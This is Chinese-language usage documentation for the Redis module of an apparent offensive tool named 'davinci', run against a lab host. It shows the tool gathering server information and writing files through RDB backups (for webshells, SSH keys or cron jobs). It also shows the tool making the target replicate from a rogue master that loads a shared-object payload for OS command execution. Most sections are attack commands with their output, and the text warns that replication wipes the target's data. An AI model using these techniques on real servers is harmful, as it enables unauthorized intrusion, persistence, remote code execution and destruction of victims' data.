# Redis



## 功能总览



- 交互式命令行
- 非交互式命令
- 自动化信息收集
- 文件写入
- 主动复制执行系统命令





## 交互式命令行



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis shell -H 192.168.83.129
2024/09/07 12:59:40 [info] connecting target...
> dbsize
2024/09/07 12:59:43 [info] execute:  [dbsize]
0
> exit
```



## 非交互式命令



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis exec -H 192.168.83.129 -c "dbsize"
2024/09/07 13:00:24 [info] connecting target...
2024/09/07 13:00:24 [info] execute:  [dbsize]
0
```





## 自动化信息收集

收集逻辑如下：

- 获取用户列表 （ACL USERS ）
- 获取基础信息（info）
- 获取数据库大小（dbsize）
- 获取所有key（SCAN 0）



使用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis auto_gather -H 192.168.83.129
2024/09/07 13:01:01 [info] connecting target...
2024/09/07 13:01:01 [info] execute:  [ACL USERS]
2024/09/07 13:01:01 [warn] ERR unknown command 'ACL'
2024/09/07 13:01:01 [info] execute:  [info]
+---------------------------------------------------------+
|                          INFO                           |
+---------------------------------------------------------+
| # Server                                                |
| ...                                                     |
+---------------------------------------------------------+
2024/09/07 13:01:01 [info] execute:  [dbsize]
+--------+
| DBSIZE |
+--------+
|      0 |
+--------+
2024/09/07 13:01:01 [info] execute:  [SCAN 0]
+-------------------+
| ALL KEYS (SCAN 0) |
+-------------------+
+-------------------+
```





## 文件写入



支持两种写文件的方式：

- RDB备份
- 主动复制

两种写文件均支持使用下列参数来指定写入内容：

- -C：直接在命令行指定写入内容
- -s：指定源文件路径，程序会读取本地文件来作为写入内容





### RDB备份写文件



该方式就是传统熟知的通过save/bgsave备份来写文件，写出来的数据会掺含一些"杂质"，这是因为save命令本身用于保存快照，采用RDB格式。一般配合的使用方式有：

- 写SSH之类的webshell
- 写SSH公钥~/.ssh/authorized_keys
- 写Linux 计划任务（在Debian发行系列不可用，并且需要root权限）



有两个限制：

- redis 7开始(version > 6.x)，dir设置默认情况下无法修改，需要修改配置文件，将enable-protected-configs修改为yes
- 如果是使用systemd来启动redis，（可能是部分版本）默认还有一个ReadWriteDirectories配置，只有配置了目标路径才能写（/tmp好像是例外的）。



本工具使用的是bgsave命令（相比save，bgsave是新开线程异步执行的，不会阻塞redis），并且在结束时会自动还原修改的设置。



使用方式：

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis writefile --rdb -H 192.168.83.129 -C '<?php phpinfo(); ?>' -t /tmp/1.php
2024/09/07 13:31:55 [info] connecting target...
2024/09/07 13:31:55 [info] execute:  [config get dir]
2024/09/07 13:31:55 [info] execute:  [config get dbfilename]
2024/09/07 13:31:55 [info] execute:  [get WLk3kqAy]
2024/09/07 13:31:55 [info] execute:  [config set dir /tmp/]
2024/09/07 13:31:55 [info] execute:  [config set dbfilename 1.php]
2024/09/07 13:31:55 [info] set dir and dbfilename success
2024/09/07 13:31:55 [info] execute:  [set WLk3kqAy


<?php phpinfo(); ?>


]
2024/09/07 13:31:55 [info] execute:  [bgsave]
Background saving started
2024/09/07 13:31:55 [info] writefile success
2024/09/07 13:31:55 [info] recovery
2024/09/07 13:31:55 [info] execute:  [del WLk3kqAy]
2024/09/07 13:31:55 [info] execute:  [config set dir /data]
2024/09/07 13:31:55 [info] execute:  [config set dbfilename dump.rdb]
```



需要注意的是

- 备份会将redis数据库的所有数据导出，如果本身数据量较大，可能会产生很多意外情况。
- 如果redis以systemd来启动，如果rdb备份导出目录无权限，则会导致redis无法连接：redis connect err:  MISCONF Redis is configured to save RDB snapshots, but it is currently not able to persist on disk...

综上，谨慎使用。



### 主从复制写文件



**主从复制会清空redis数据！主从复制会清空redis数据！主从复制会清空redis数据！谨慎使用**



利用方式如下，其中-l参数用于指定本地机器的ip，工具会在本地开启一个rogue master等待目标redis回连，因此该利用方式也必须要求目标机器能够连接工具所在的机器。此外还有一个--loport用于指定master的开发端口，该参数不是必须的，如果不指定会随机选择一个可用端口。

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis writefile --master -H 192.168.83.129 -C '<?php phpinfo(); ?>' -t /tmp/1.php -l 192.168.83.128 --lport 6379
2024/09/07 13:41:47 [info] connecting target...
2024/09/07 13:41:47 [info] backup data:  ./redis-backup_pSyj5C.txt
2024/09/07 13:41:47 [info] you can restore it with the following command: redis-cli --pipe < redis-backup.txt
2024/09/07 13:41:47 [info] execute:  [config get dir]
2024/09/07 13:41:47 [info] execute:  [config get dbfilename]
2024/09/07 13:41:47 [info] execute:  [config set dir /tmp/]
2024/09/07 13:41:47 [info] execute:  [config set dbfilename 1.php]
2024/09/07 13:41:47 [info] rogue redis master  192.168.83.128:6379
2024/09/07 13:41:47 [info] (local) start listening 6379
2024/09/07 13:41:47 [info] (local) waiting for connection
2024/09/07 13:41:47 [info] execute:  [SLAVEOF 192.168.83.128 6379]
2024/09/07 13:41:47 [info] (local) get connection:  192.168.83.129:46776
2024/09/07 13:41:47 [info] ->receive: PING
2024/09/07 13:41:47 [info] <-send   : PONG
2024/09/07 13:41:47 [info] ->receive: REPLCONF
2024/09/07 13:41:47 [info] <-send   : OK
2024/09/07 13:41:47 [info] ->receive: REPLCONF
2024/09/07 13:41:47 [info] <-send   : OK
2024/09/07 13:41:47 [info] ->receive: PSYNC 234e09dd2eff0ffa0c8564e76a1c5205f410f791 1
2024/09/07 13:41:47 [info] <-send   : {payload}
2024/09/07 13:41:49 [info] writefile success
2024/09/07 13:41:49 [info] execute:  [SLAVEOF NO ONE]
2024/09/07 13:41:49 [info] recovery
2024/09/07 13:41:49 [info] execute:  [config set dir /data]
2024/09/07 13:41:49 [info] execute:  [config set dbfilename dump.rdb]
```



默认设置下，工具会尝试使用redisdump备份目标redis的数据，备份到本地主机文件：`redis-backup_{rand_5}.txt`，你可以通过如下命令还原数据（不对数据完整性做保证）：

```
redis-cli --pipe < redis-backup.txt
```



如果无需备份数据，可以添加`--no-backup`参数

```
./davinci redis writefile --master -H 192.168.83.129 -C '<?php phpinfo(); ?>' -t /tmp/1.php -l 192.168.83.128 --lport 6379 --no-backup
```







## 主动复制执行系统命令



**主从复制会清空redis数据！主从复制会清空redis数据！主从复制会清空redis数据！谨慎使用**



该利用方式实际上在”主从复制写文件“的基础上写入一个动态链接库，在redis 4.0之后，支持了自定义模块，通过module load加载链接库即可执行命令。工具内置了linux三种架构的payload：X86_32、X86_64、ARM64。

你也可以通过/davinci/lib/redis/下的文件自行编译对应架构的payload：

```
gcc eval.c -shared -fPIC -o eval.so
```



使用方式：

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis osshell -H 192.168.83.129 -l 192.168.83.128
2024/09/07 13:47:54 [info] connecting target...
2024/09/07 13:47:54 [info] execute:  [module list]
2024/09/07 13:47:54 [info] modLoaded:  false
2024/09/07 13:47:54 [info] execute:  [info]
2024/09/07 13:47:54 [info] os: linux , platform: x86_64,
2024/09/07 13:47:54 [info] backup data:  ./redis-backup_xtdJAF.txt
2024/09/07 13:47:54 [info] you can restore it with the following command: redis-cli --pipe < redis-backup.txt
2024/09/07 13:47:54 [info] execute:  [config get dir]
2024/09/07 13:47:54 [info] execute:  [config get dbfilename]
2024/09/07 13:47:55 [info] execute:  [config set dir /tmp/]
2024/09/07 13:47:55 [info] execute:  [config set dbfilename module_2Neqr9.so]
2024/09/07 13:47:55 [info] rogue redis master  192.168.83.128:33207
2024/09/07 13:47:55 [info] (local) start listening 33207
2024/09/07 13:47:55 [info] (local) waiting for connection
2024/09/07 13:47:55 [info] execute:  [SLAVEOF 192.168.83.128 33207]
2024/09/07 13:47:55 [info] (local) get connection:  192.168.83.129:59952
2024/09/07 13:47:55 [info] ->receive: PING
2024/09/07 13:47:55 [info] <-send   : PONG
2024/09/07 13:47:55 [info] ->receive: REPLCONF
2024/09/07 13:47:55 [info] <-send   : OK
2024/09/07 13:47:55 [info] ->receive: REPLCONF
2024/09/07 13:47:55 [info] <-send   : OK
2024/09/07 13:47:55 [info] ->receive: PSYNC cad761a1c0a3a335a090f473ff24959d6302d7b5 1
2024/09/07 13:47:55 [info] <-send   : {payload}
2024/09/07 13:47:57 [info] writefile success
2024/09/07 13:47:57 [info] execute:  [SLAVEOF NO ONE]
2024/09/07 13:47:57 [info] recovery
2024/09/07 13:47:57 [info] execute:  [config set dir /data]
2024/09/07 13:47:57 [info] execute:  [config set dbfilename dump.rdb]
2024/09/07 13:47:57 [info] execute:  [module load /tmp/module_2Neqr9.so]
2024/09/07 13:47:57 [info] load modlue success
> whoami
2024/09/07 13:47:59 [info] execute:  [system.exec whoami]
redis
```

注：数据备份和还原和上一节主从复制写文件完全一致。



在退出shell后不会主动清理模块，因此再次使用就无需重新写入和加载模块了。

你也可以使用`--no-interactive`和`-C`来非交互式执行命令

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis osshell -H 192.168.83.129 -l 192.168.83.128 --no-interactive -c "whoami"
2024/09/07 13:50:00 [info] connecting target...
2024/09/07 13:50:00 [info] execute:  [module list]
2024/09/07 13:50:00 [info] modLoaded:  true
2024/09/07 13:50:00 [info] execute:  [system.exec whoami]
redis
```



如果你需要删除模块，可以执行如下命令：

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci redis exec -H 192.168.83.129 -c "module unload system"
2024/09/07 13:51:07 [info] connecting target...
2024/09/07 13:51:07 [info] execute:  [module unload system]
OK
```



